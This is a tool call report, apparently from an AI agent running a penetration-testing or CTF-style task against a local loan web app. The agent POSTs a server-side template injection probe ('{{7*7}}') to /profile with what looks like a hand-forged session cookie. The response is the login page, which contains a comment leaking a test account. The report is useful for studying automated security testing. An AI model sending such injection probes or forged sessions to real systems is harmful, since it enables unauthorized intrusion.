# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-1-3
- **Identifier**: post_profile_name_ssti_probe
- **Call ID**: 3JCzS6aORMWFAKbhjXNOutWRutM

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
content-type: application/x-www-form-urlencoded
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS3jg.oX2IXDiI7NhMsl4HFG-pJfVAJFc'
https: auto
method: POST
post-params: name={{7*7}}&lastname=Doe&email=john@example.com&loan_amount=10000.0&loan_term_months=60&monthly_payment=212.47
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32848/profile
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32848/profile)
[info] redirect #1 [302] -> /home
[info] redirect #2 [302] -> /login
[info] request packet (208 bytes):
GET /login HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Referer: //127.0.0.1:32848/home


[info] remote 127.0.0.1:32848 is open
[info] dns: 157ns, connect: 293.883µs, server: 1.41473ms, total: 2.001686ms
[info] response: HTTP/1.1 200 OK (body size: 1642)
[info] request packet [size:208] saved to /home/djx/yakit-projects/temp/http-request-2193264819.txt
[info] response packet [size:1879] saved to /home/djx/yakit-projects/temp/http-response-1410322367.txt
[info] 2 redirects recorded, saved to /home/djx/yakit-projects/temp/http-redirect-logs-3955545830.txt
[info] response packet (1879 bytes):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 02:23:54 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 1642

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Login</title>
    <link href="/static/css/bootstrap.min.css" rel="stylesheet">
    <link rel="stylesheet" href="/static/css/style.css">
</head>
<body>
    <!-- TODO: Delete the testing account (test:test). --> 
    <div class="container">
        <div class="row justify-content-center mt-5">
            <div class="col-md-6">
                <div class="card">
                    <div class="card-body">
                        <h2 class="card-title text-center">Login</h2>
                        <form id="loginForm" action="/login" method="post">
                            <div class="mb-3">
                                <label for="username" class="form-label">Username:</label>
                                <input type="text" class="form-control" id="username" name="username" required>
                            </div>
                            <div class="mb-3">
                                <label for="password" class="form-label">Password:</label>
                                <input type="password" class="form-control" id="password" name="password" required>
                            </div>
                            <button type="submit" class="btn btn-primary">Login</button>
                        </form>
                        
                    </div>
                </div>
            </div>
        </div>
    </div>

    <!-- Bootstrap Bundle with Popper -->
    <script src="/static/js/bootstrap.bundle.min.js"></script>
</body>
</html>
``````````

## STDERR

(empty)
